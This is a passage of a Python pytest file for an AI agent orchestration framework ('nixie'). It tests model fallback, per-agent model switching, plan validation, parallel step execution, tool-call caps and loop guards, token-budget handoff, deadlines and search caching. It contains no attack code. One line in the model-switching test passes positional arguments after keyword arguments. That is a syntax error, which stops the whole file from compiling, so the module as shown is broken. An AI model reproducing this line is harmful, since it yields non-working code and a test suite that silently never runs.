    assert res.error == "token_budget_exceeded"
    assert res.partial is True
    # the first call pushed 120k tokens over the 100k budget →
    # the SECOND iteration must refuse to dial out again
    assert calls["n"] == 1
    assert ctx.usage["prompt"] == 60_000 and ctx.usage["completion"] == 60_000


@pytest.mark.asyncio
async def test_agent_falls_back_to_next_model():
    from types import SimpleNamespace

    from nixie.core.agent import BaseAgent

    events = []

    class _Bus:
        async def emit(self, type_, **kw):
            events.append((type_, kw))

    class _Store:
        def add_interaction(self, *a, **k):
            pass

    class _Learner:
        def memory_context(self, *a, **k):
            return ""

    class _P1:
        name = "groq"
        has_key = True
        models = ["m1"]

        async def chat(self, *a, **k):
            raise RuntimeError("boom")

    class _P2:
        name = "openai"
        has_key = True
        models = ["m2"]

        async def chat(self, *a, **k):
            return SimpleNamespace(tool_calls=[], text="fallback answer", usage={}, assistant_msg={})

    ctx = SimpleNamespace(
        task_id=1, depth=0, store=_Store(), bus=_Bus(), learner=_Learner(),
        providers=SimpleNamespace(get=lambda name: {"groq": _P1(), "openai": _P2()}[name]),
        settings={"bindings": {"t": {"provider": "groq", "model": "m1",
                                     "fallbacks": ["openai/m2"]}},
                  "default_provider": "groq"},
        usage={"prompt": 0, "completion": 0, "calls": 0, "models": {}},
    )
    agent = BaseAgent("t", "T", "x", "r", "sys", tools=[], max_steps=4)
    res = await agent.run("hi", ctx)
    assert res.ok is True and res.reply == "fallback answer"
    assert res.model == "m2" and res.provider == "openai"
    assert res.is_fallback is True
    assert res.fallback_from == "groq/m1"
    fb = [e for e in events if e[0] == "model_fallback"]
    assert fb and fb[0][1]["from_model"] == "m1" and fb[0][1]["model"] == "m2"


@pytest.mark.asyncio
async def test_agent_all_models_failed_reports_last_error():
    from types import SimpleNamespace

    from nixie.core.agent import BaseAgent

    class _Bus:
        async def emit(self, *a, **k):
            pass

    class _Store:
        def add_interaction(self, *a, **k):
            pass

    class _Learner:
        def memory_context(self, *a, **k):
            return ""

    class _Prov:
        name = "groq"
        has_key = True
        models = ["m1"]

        async def chat(self, *a, **k):
            return SimpleNamespace(tool_calls=[], text="", usage={}, assistant_msg={})

    ctx = SimpleNamespace(
        task_id=1, depth=0, store=_Store(), bus=_Bus(), learner=_Learner(),
        providers=SimpleNamespace(get=lambda name: _Prov()),
        settings={"bindings": {"t": {"provider": "groq", "model": "m1"}}, "default_provider": "groq"},
    )
    agent = BaseAgent("t", "T", "x", "r", "sys", tools=[], max_steps=8)
    res = await agent.run("hi", ctx)
    # single-model chain: the empty-reply cap is the failure mode we report
    assert res.ok is False
    assert res.error == "model_empty_reply"
    assert "model" in res.reply.lower()


@pytest.mark.asyncio
async def test_switch_agent_model_scopes(tmp_path, monkeypatch):
    """session → orchestrator overlay + immediate in-memory effect;
    permanent → settings.json written (fallbacks preserved) + WS event."""
    import json as _json
    from types import SimpleNamespace

    from nixie.core import config
    from nixie.tools.router_tools import switch_agent_model

    monkeypatch.setattr(config, "SETTINGS_PATH", tmp_path / "settings.json")
    events = []

    class _Bus:
        async def emit(self, type_, **kw):
            events.append((type_, kw))

    class _Orch:
        def set_session_binding(self, key, prov, model):
            self.set = (key, prov, model)
            return {"provider": prov, "model": model}

    ctx = SimpleNamespace(
        settings={"bindings": {"coder": {"provider": "groq", "model": "a"}}},
        bus=_Bus(),
        orchestrator=_Orch(),
        providers=SimpleNamespace(
            get=lambda n: SimpleNamespace(name=n, has_key=True, models=["m"]) if n == "groq" else None
        ),
    )
    res = await switch_agent_model(ctx=ctx, agent="coder", provider="groq", model="b", scope="session")
    assert res["ok"] is True
    assert ctx.orchestrator.set == ("coder", "groq", "b")
    assert ctx.settings["bindings"]["coder"]["model"] == "b"  # effective for the rest of this task

    res2 = await switch_agent_model(ctx=ctx, agent="coder", "groq", "c", scope="permanent") if False else None
    res2 = await switch_agent_model(ctx=ctx, agent="coder", provider="groq", model="c", scope="permanent")
    assert res2["ok"] is True
    saved = _json.loads((tmp_path / "settings.json").read_text(encoding="utf-8"))
    assert saved["bindings"]["coder"]["model"] == "c"
    assert saved["bindings"]["coder"]["fallbacks"]  # default chain preserved, not dropped
    assert any(e[0] == "model_switched" for e in events)

    # unknown agent / bad scope are rejected cleanly
    res3 = await switch_agent_model(ctx=ctx, agent="nope", provider="groq", model="x", scope="session")
    assert res3["ok"] is False
    res4 = await switch_agent_model(ctx=ctx, agent="coder", provider="groq", model="x", scope="forever")
    assert res4["ok"] is False


@pytest.mark.asyncio
async def test_list_available_models_and_test_model():
    from types import SimpleNamespace

    from nixie.tools.router_tools import list_available_models, test_model

    ctx = SimpleNamespace(
        providers=SimpleNamespace(
            all=lambda: [
                {"name": "groq", "label": "Groq", "has_key": True, "is_local": False,
                 "capabilities": ["chat", "tools"], "models": ["m1"]},
                {"name": "x", "label": "X", "has_key": False, "is_local": False,
                 "capabilities": [], "models": []},
            ],
            get=lambda n: None,
        )
    )
    res = await list_available_models(ctx=ctx)
    assert res["ok"] and len(res["providers"]) == 2
    res2 = await list_available_models(ctx=ctx, provider="groq")
    assert len(res2["providers"]) == 1 and res2["providers"][0]["capabilities"] == ["chat", "tools"]

    class _P:
        name = "groq"
        has_key = True

        async def chat(self, msgs, model=None, **k):
            return SimpleNamespace(text="pong")

        async def ping(self):
            return True, "3 models"

    ctx2 = SimpleNamespace(providers=SimpleNamespace(get=lambda n: _P() if n == "groq" else None))
    r = await test_model(ctx=ctx2, provider="groq", model="m1")
    assert r["ok"] is True and r["latency_ms"] >= 0
    r2 = await test_model(ctx=ctx2, provider="nope")
    assert r2["ok"] is False


# ── Phase 3: planner + parallel DAG execution
def test_plan_validation_rejects_bad_plans():
    from nixie.tools.plan_tools import _validate_plan

    assert _validate_plan([]) != ""
    assert _validate_plan("not a list") != ""
    assert _validate_plan([{"id": "s1", "agent": "coder"}]) != ""  # no task
    assert _validate_plan([{"id": "s1", "task": "t"}]) != ""  # no agent
    assert _validate_plan([{"id": "s1", "agent": "coder", "task": "t"},
                           {"id": "s1", "agent": "coder", "task": "t"}]) != ""  # dup id
    assert _validate_plan([{"id": "s1", "agent": "coder", "task": "t", "depends_on": ["nope"]}]) != ""
    # dependency cycle: s1 → s2 → s1
    assert _validate_plan([
        {"id": "s1", "agent": "coder", "task": "t", "depends_on": ["s2"]},
        {"id": "s2", "agent": "coder", "task": "t", "depends_on": ["s1"]},
    ]) != ""
    # a valid plan passes
    assert _validate_plan([
        {"id": "s1", "agent": "coder", "task": "t"},
        {"id": "s2", "agent": "writer", "task": "t", "depends_on": ["s1"]},
    ]) == ""


@pytest.mark.asyncio
async def test_plan_and_run_executes_steps_in_parallel():
    """Independent steps (depends_on: []) must run CONCURRENTLY — that's the
    whole point of the planner — and dependent steps get compact summaries."""
    import asyncio
    from types import SimpleNamespace

    from nixie.tools.plan_tools import plan_and_run

    events = []

    class _Bus:
        async def emit(self, type_, **kw):
            events.append((type_, kw))

    concurrency = {"now": 0, "max": 0}
    calls = []

    class _Orch:
        async def run_agent(self, key, task, context, ctx):
            calls.append((key, task))
            concurrency["now"] += 1
            concurrency["max"] = max(concurrency["max"], concurrency["now"])
            await asyncio.sleep(0.05)
            concurrency["now"] -= 1
            return {"ok": True, "reply": f"result from {key}"}

    class _Agents:
        def get(self, key):
            return object()  # every specialist exists

    orch = _Orch()
    orch.agents = _Agents()

    ctx = SimpleNamespace(bus=_Bus(), orchestrator=orch)
    res = await plan_and_run(
        ctx=ctx, goal="research and write",
        steps=[
            {"id": "s1", "agent": "researcher", "task": "find a", "max_output_chars": 50},
            {"id": "s2", "agent": "scraper", "task": "find b", "max_output_chars": 50},
            {"id": "s3", "agent": "writer", "task": "synthesize", "depends_on": ["s1", "s2"]},
        ],
    )
    assert res["ok"] is True
    # s1 and s2 truly ran at the same time
    assert concurrency["max"] == 2, "independent steps must run in parallel"
    # the writer step received the compact summaries of s1 + s2
    writer_task = [t for k, t in calls if k == "writer"][0]
    assert "[Results from earlier plan steps" in writer_task
    assert "result from researcher" in writer_task and "result from scraper" in writer_task
    # step statuses
    by_id = {s["id"]: s for s in res["steps"]}
    assert all(by_id[s]["status"] == "done" for s in ("s1", "s2", "s3"))
    assert "result from writer" in res["final_brief"]
    # events: plan_created → step starts/dones → plan_done
    types = [e[0] for e in events]
    assert types[0] == "plan_created" and types[-1] == "plan_done"
    assert types.count("plan_step_start") == 3 and types.count("plan_step_done") == 3


@pytest.mark.asyncio
async def test_plan_skips_dependents_of_failed_steps():
    from types import SimpleNamespace

    from nixie.tools.plan_tools import plan_and_run

    events = []

    class _Bus:
        async def emit(self, type_, **kw):
            events.append((type_, kw))

    class _Orch:
        async def run_agent(self, key, task, context, ctx):
            if "boom" in task:
                return {"ok": False, "reply": "", "error": "exploded"}
            return {"ok": True, "reply": f"{key} ok"}

    class _Agents:
        def get(self, key):
            return object()

    orch = _Orch()
    orch.agents = _Agents()

    ctx = SimpleNamespace(bus=_Bus(), orchestrator=orch)
    res = await plan_and_run(
        ctx=ctx, goal="partial success",
        steps=[
            {"id": "s1", "agent": "researcher", "task": "boom"},
            {"id": "s2", "agent": "writer", "task": "needs s1", "depends_on": ["s1"]},
            {"id": "s3", "agent": "coder", "task": "independent"},
        ],
    )
    by_id = {s["id"]: s for s in res["steps"]}
    assert by_id["s1"]["status"] == "failed"
    assert by_id["s2"]["status"] == "skipped"  # never runs — its dep failed
    assert by_id["s3"]["status"] == "done"  # independent step still finishes
    assert res["ok"] is False
    assert res["failed"] == ["s1"] and res["skipped"] == ["s2"]
    skipped_ev = [e for e in events if e[0] == "plan_step_failed" and e[1].get("skipped")]
    assert skipped_ev, "skipped steps must emit a plan_step_failed(skipped=True) event"


@pytest.mark.asyncio
async def test_plan_rejects_nested_planning_and_unknown_agents():
    from types import SimpleNamespace

    from nixie.tools.plan_tools import plan_and_run

    class _Bus:
        async def emit(self, *a, **k):
            pass

    class _Agents:
        def get(self, key):
            return object() if key != "ghost" else None

    orch = SimpleNamespace(agents=_Agents())
    ctx = SimpleNamespace(bus=_Bus(), orchestrator=orch)

    r1 = await plan_and_run(ctx=ctx, goal="g", steps=[
        {"id": "s1", "agent": "planner", "task": "recurse"},
    ])
    assert r1["ok"] is False and "planner" in r1["error"]

    r2 = await plan_and_run(ctx=ctx, goal="g", steps=[
        {"id": "s1", "agent": "ghost", "task": "boo"},
    ])
    assert r2["ok"] is False and "ghost" in r2["error"]


def test_manager_toolset_is_lean():
    """The manager's fixed per-turn schema overhead was ~2,339 tokens with 30
    tools; the lean core (12 tools, every documented feature kept) keeps it
    well under that. Guards against accidental regrowth."""
    import json

    from nixie.agents.builtin import MANAGER_TOOLS
    from nixie.tools import schemas_for

    schemas = schemas_for(MANAGER_TOOLS)
    est_tokens = len(json.dumps(schemas)) // 4
    assert len(MANAGER_TOOLS) <= 14, "manager toolset crept back up"
    assert est_tokens < 1400, f"manager tool schemas ≈{est_tokens} tokens — too fat"
    # the documented manager powers are still all there
    for must in ("delegate", "plan_and_run", "screen_ask", "system_download_media",
                 "media_speak", "media_video_analyze", "media_image_analyze",
                 "switch_agent_model", "system_info"):
        assert must in MANAGER_TOOLS, f"{must} dropped from the manager!"


def test_routing_mode_hints_and_setting():
    from nixie.core.config import DEFAULT_SETTINGS
    from nixie.core.orchestrator import Orchestrator

    assert DEFAULT_SETTINGS["routing_mode"] == "auto"  # no hint in auto mode
    assert "planner" in Orchestrator.ROUTING_HINTS["planned"].lower()
    assert "not delegate" in Orchestrator.ROUTING_HINTS["direct"].lower()
    assert Orchestrator.ROUTING_HINTS.get("auto") is None


# ── Phase 3.5: anti-loop guardrails + budget-aware handoff
def test_tool_ledger_duplicate_cached_then_blocked():
    """1st call runs, 2nd identical call returns the cached result with a
    move-forward hint, 3rd identical call is blocked outright."""
    from nixie.core.guardrails import ToolLedger

    led = ToolLedger()
    args = {"query": "top AI news"}
    settings = {"tool_caps": {}}

    assert led.check("researcher", 1, "web_search", args, settings) is None  # allowed
    result = {"ok": True, "result": "news list"}
    led.record("researcher", 1, "web_search", args, result)

    second = led.check("researcher", 1, "web_search", args, settings)
    assert second is not None and second.get("cached") is True
    assert second.get("result") == "news list"
    assert "already ran" in second["hint"].lower()

    third = led.check("researcher", 1, "web_search", args, settings)
    assert third is not None and third.get("blocked") is True and third["ok"] is False


def test_tool_ledger_per_subtask_and_task_caps():
    """web_search cap 4 per subtask, 5 per task; parallel subtasks get
    separate subtask budgets but share the task budget."""
    from nixie.core.guardrails import ToolLedger

    led = ToolLedger()
    settings = {"tool_caps": {"web_search": 4, "web_search_task": 5}}

    for i in range(4):  # subtask 1: four different queries — all allowed
        a = {"query": f"q{i}"}
        assert led.check("researcher", 1, "web_search", a, settings) is None
        led.record("researcher", 1, "web_search", a, {"ok": True})
    # 5th search in the SAME subtask → blocked by the per-subtask cap
    fifth = led.check("researcher", 1, "web_search", {"query": "q-new"}, settings)
    assert fifth is not None and fifth.get("blocked") is True and "cap" in fifth["error"].lower()
    # a parallel subtask (different id) still has its own subtask budget…
    assert led.check("researcher", 2, "web_search", {"query": "other"}, settings) is None
    led.record("researcher", 2, "web_search", {"query": "other"}, {"ok": True})
    # …but the shared TASK budget (5, now exhausted) blocks both subtasks
    task_blocked = led.check("researcher", 2, "web_search", {"query": "another"}, settings)
    assert task_blocked is not None and task_blocked.get("blocked") is True
    assert task_blocked.get("guard") == "tool_cap_task"


def test_manager_blocked_from_double_dispatch():
    """delegate→planner and plan_and_run are mutually exclusive per goal:
    a second planning dispatch after a SUCCESS is blocked; after a FAILURE
    the other route is allowed; near-identical delegate goals reuse the
    earlier reply instead of re-running; trivial goals never plan."""
    from nixie.core.guardrails import ToolLedger

    led = ToolLedger()
    settings = {"tool_caps": {}}
    goal = {"agent": "planner", "task": "Research the top 3 AI news with sources"}

    assert led.check("manager", 1, "delegate", goal, settings) is None
    led.record("manager", 1, "delegate", goal, {"ok": True, "result": "the plan ran fine"})

    # same goal via delegate→planner AGAIN → BLOCKED (double dispatch), not re-run
    dup = led.check("manager", 1, "delegate", goal, settings)
    assert dup is not None and dup.get("blocked") is True
    assert dup.get("guard") == "double_dispatch"

    # same goal via plan_and_run → BLOCKED too (delegate and plan_and_run
    # are mutually exclusive per goal)
    blocked = led.check("manager", 1, "plan_and_run", {"goal": "Research the top 3 AI news with sources", "steps": []}, settings)
    assert blocked is not None and blocked.get("blocked") is True and blocked.get("guard") == "double_dispatch"

    # a reworded delegate to a normal specialist reuses the earlier reply
    res_goal = {"agent": "researcher", "task": "Find the latest AI headlines for me"}
    assert led.check("manager", 1, "delegate", res_goal, settings) is None
    led.record("manager", 1, "delegate", res_goal, {"ok": True, "result": "headline list"})
    again = led.check("manager", 1, "delegate", {"agent": "researcher", "task": "find the latest AI headlines for me!"}, settings)
    assert again is not None and again.get("cached") is True and again.get("result") == "headline list"

    # trivial request never plans
    triv = led.check("manager", 1, "plan_and_run", {"goal": "hi, kya haal?", "steps": []}, settings)
    assert triv is not None and triv.get("guard") == "trivial_request"

    # a FAILED planning dispatch allows a retry through the other route
    led2 = ToolLedger()
    fail = {"agent": "planner", "task": "build me a website with 5 pages"}
    assert led2.check("manager", 1, "delegate", fail, settings) is None
    led2.record("manager", 1, "delegate", fail, {"ok": False, "error": "no key"})
    retry = led2.check("manager", 1, "plan_and_run", {"goal": "build me a website with 5 pages", "steps": []}, settings)
    assert retry is None  # allowed — the first attempt failed cleanly


def test_guardrails_looks_trivial():
    from nixie.core.guardrails import looks_trivial

    for t in ("hi", "hello nixie", "thanks a lot", "ok", "bye", "acha", "theek hai"):
        assert looks_trivial(t), t
    for t in ("battery kitni hai", "abhi kitna time hua", "kya time hua hai"):
        assert looks_trivial(t), t
    # real work is never trivial
    for t in (
        "Research the top 3 AI news from this week with sources",
        "battery health report likho with stats and charts",
        "write a python script that checks battery and posts to notion",
    ):
        assert not looks_trivial(t), t


@pytest.mark.asyncio
async def test_tool_cap_triggers_forced_synthesis():
    """When the per-tool cap blocks every remaining search, the agent must
    stop calling tools and produce a real final answer via ONE forced
    synthesis call with tools=None (never a bare token_budget error)."""
    import json as _json
    from types import SimpleNamespace

    from nixie.core import agent as agent_mod
    from nixie.core.agent import BaseAgent
    from nixie.core.guardrails import ToolLedger

    class _Bus:
        def __init__(self):
            self.events = []

        async def emit(self, type_, **kw):
            self.events.append((type_, kw))

    class _Store:
        def add_interaction(self, *a, **k):
            pass

    class _Learner:
        def memory_context(self, *a, **k):
            return ""

    synth_calls = {"tools": []}
    n = {"i": 0}

    class _Prov:
        name = "groq"
        has_key = True
        models = ["m"]

        async def chat(self, msgs, model=None, tools=None, **k):
            synth_calls["tools"].append(tools)
            if tools:  # working turns: keep wanting NEW searches (no dup guard escape)
                q = f"ai news part {n['i']}"
                n["i"] += 1
                return SimpleNamespace(
                    tool_calls=[{"id": "c1", "name": "web_search", "arguments": _json.dumps({"query": q})}],
                    text="", usage={"prompt_tokens": 10, "completion_tokens": 5},
                    assistant_msg={"role": "assistant", "content": "", "tool_calls": []},
                )
            return SimpleNamespace(tool_calls=[], text="Here are the top 3 AI stories: …",
                                   usage={}, assistant_msg={})

    async def _fake_execute(name, args, ctx):
        return {"ok": True, "result": f"searched {args.get('query')}"}

    real_execute = agent_mod.execute
    agent_mod.execute = _fake_execute
    try:
        ctx = SimpleNamespace(
            task_id=1, depth=0, store=_Store(), bus=_Bus(), learner=_Learner(),
            providers=SimpleNamespace(get=lambda name: _Prov()),
            settings={"bindings": {"t": {"provider": "groq", "model": "m"}},
                      "default_provider": "groq",
                      "tool_caps": {"web_search": 1}, "subtask_timeout_s": 30},
            usage={"prompt": 0, "completion": 0, "calls": 0, "models": {}},
            tool_ledger=ToolLedger(),
        )
        agent = BaseAgent("t", "T", "x", "r", "sys", tools=["web_search"], max_steps=8)
        res = await agent.run("research ai news", ctx)
    finally:
        agent_mod.execute = real_execute
    assert res.ok is True and res.partial is True
    assert res.error == "forced_synthesis:ran_out_of_steps"
    assert res.reply.startswith("Here are the top 3")
    assert None in synth_calls["tools"], "the final turn must be a tools=None call"
    # the loop guard fired on the capped search (first block is the cap —
    # every search used fresh arguments, so only the CAP could stop them)
    guards = [e for e in ctx.bus.events if e[0] == "loop_guard_triggered"]
    assert guards and guards[0][1]["guard"] == "tool_cap_subtask"


@pytest.mark.asyncio
async def test_soft_budget_handoff_finishes_ok():
    """Crossing the SOFT token threshold mid-work must compact a handoff
    packet, switch to the fallback model and FINISH ok=True — not wait for
    the 100% hard fail."""
    from types import SimpleNamespace

    from nixie.core.agent import BaseAgent

    class _Bus:
        def __init__(self):
            self.events = []

        async def emit(self, type_, **kw):
            self.events.append((type_, kw))

    class _Store:
        def add_interaction(self, *a, **k):
            pass

    class _Learner:
        def memory_context(self, *a, **k):
            return ""

    class _P1:
        name = "groq"
        has_key = True
        models = ["m1"]

        async def chat(self, msgs, model=None, tools=None, **k):
            return SimpleNamespace(
                tool_calls=[{"id": "c1", "name": "web_search", "arguments": '{"query": "ai news"}'}],
                text="", usage={"prompt_tokens": 500, "completion_tokens": 250},
                assistant_msg={"role": "assistant", "content": "", "tool_calls": []},
            )

    class _P2:
        name = "openai"
        has_key = True
        models = ["m2"]

        async def chat(self, msgs, model=None, tools=None, **k):
            blob = str(msgs)
            assert "HANDOFF PACKET" in blob, "the handoff packet must seed the new model's context"
            return SimpleNamespace(tool_calls=[], text="finished via handoff model",
                                   usage={}, assistant_msg={})

    ctx = SimpleNamespace(
        task_id=1, depth=0, store=_Store(), bus=_Bus(), learner=_Learner(),
        providers=SimpleNamespace(get=lambda name: {"groq": _P1(), "openai": _P2()}[name]),
        settings={"bindings": {"t": {"provider": "groq", "model": "m1",
                                     "fallbacks": ["openai/m2"]}},
                  "default_provider": "groq",
                  "max_task_tokens": 1000, "budget_handoff_threshold": 0.70,
                  "subtask_timeout_s": 30},
        usage={"prompt": 0, "completion": 0, "calls": 0, "models": {}},
    )
    agent = BaseAgent("t", "T", "x", "r", "sys", tools=["web_search"], max_steps=6)
    res = await agent.run("research ai news", ctx)
    assert res.ok is True and res.reply == "finished via handoff model"
    assert res.model == "m2" and res.provider == "openai"
    assert res.handoff_from == "groq/m1" and res.handoff_to == "openai/m2"
    assert res.handoff_reason == "soft_token_budget"
    ho = [e for e in ctx.bus.events if e[0] == "budget_handoff"]
    assert ho and ho[0][1]["handoff_from"] == "groq/m1" and ho[0][1]["handoff_to"] == "openai/m2"


@pytest.mark.asyncio
async def test_wall_clock_deadline_partial_synthesis():
    """A looping agent past its subtask wall-clock deadline must return a
    best-effort partial synthesis quickly instead of hanging for minutes."""
    import asyncio
    import time as _time
    from types import SimpleNamespace

    from nixie.core import agent as agent_mod
    from nixie.core.agent import BaseAgent

    class _Bus:
        async def emit(self, *a, **k):
            pass

    class _Store:
        def add_interaction(self, *a, **k):
            pass

    class _Learner:
        def memory_context(self, *a, **k):
            return ""

    class _Prov:
        name = "groq"
        has_key = True
        models = ["m"]

        async def chat(self, msgs, model=None, tools=None, **k):
            if tools:  # working turns keep asking for (sleepy) tool calls
                await asyncio.sleep(0.05)
                return SimpleNamespace(
                    tool_calls=[{"id": "c1", "name": "web_search", "arguments": '{"query": "q"}'}],
                    text="", usage={},
                    assistant_msg={"role": "assistant", "content": "", "tool_calls": []},
                )
            return SimpleNamespace(tool_calls=[], text="best-effort partial answer",
                                   usage={}, assistant_msg={})

    async def _fake_execute(name, args, ctx):
        return {"ok": True, "result": "q results"}

    real_execute = agent_mod.execute
    agent_mod.execute = _fake_execute
    try:
        ctx = SimpleNamespace(
            task_id=1, depth=0, store=_Store(), bus=_Bus(), learner=_Learner(),
            providers=SimpleNamespace(get=lambda name: _Prov()),
            settings={"bindings": {"t": {"provider": "groq", "model": "m"}},
                      "default_provider": "groq", "subtask_timeout_s": 0.15},
        )
        agent = BaseAgent("t", "T", "x", "r", "sys", tools=["web_search"], max_steps=50)
        t0 = _time.monotonic()
        res = await agent.run("slow research task", ctx)
        elapsed = _time.monotonic() - t0
    finally:
        agent_mod.execute = real_execute
    assert res.ok is True and res.partial is True
    assert res.reply == "best-effort partial answer"
    assert "deadline" in res.error
    assert elapsed < 5.0, f"deadline guard must stop the loop fast (took {elapsed:.2f}s)"


@pytest.mark.asyncio
async def test_web_tool_ttl_cache():
    """Repeated/parallel identical searches and scrapes reuse a short-TTL
    cache instead of re-hitting DuckDuckGo or the same URL."""
    import sys
    import types as _types
    from types import SimpleNamespace

    from nixie.tools import scrape as sc

    sc.clear_tool_cache()
    calls = {"fetch": 0, "ddgs": 0}

    async def _fake_fetch(url):
        calls["fetch"] += 1
        return (f"<html><head><title>T {url}</title></head><body><p>hello {url}</p></body></html>", url)

    orig_fetch = sc._fetch_html
    sc._fetch_html = _fake_fetch

    fake_ddgs = _types.ModuleType("ddgs")

    class _DDGS:
        def __init__(self):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def text(self, query, max_results=6):
            calls["ddgs"] += 1
            return [{"title": "t", "href": "https://x", "body": "b"}]

    fake_ddgs.DDGS = _DDGS
    real_ddgs = sys.modules.get("ddgs")
    sys.modules["ddgs"] = fake_ddgs

    try:
        ctx = SimpleNamespace()
        r1 = await sc.web_search(ctx=ctx, query="top ai news", max_results=6)
        r2 = await sc.web_search(ctx=ctx, query="TOP   AI News", max_results=6)  # same query, reworded
        assert r1["ok"] and r2["ok"]
        assert r2.get("cached") is True
        assert calls["ddgs"] == 1, "identical searches must not re-hit DuckDuckGo"

        s1 = await sc.web_scrape(ctx=ctx, url="https://example.com/a")
        s2 = await sc.web_scrape(ctx=ctx, url="https://example.com/a")
        assert s1["ok"] and s2.get("cached") is True
        assert calls["fetch"] == 1, "identical scrapes must not re-fetch the URL"
    finally:
        sc._fetch_html = orig_fetch
        if real_ddgs is not None:
            sys.modules["ddgs"] = real_ddgs
        else:
            sys.modules.pop("ddgs", None)
        sc.clear_tool_cache()
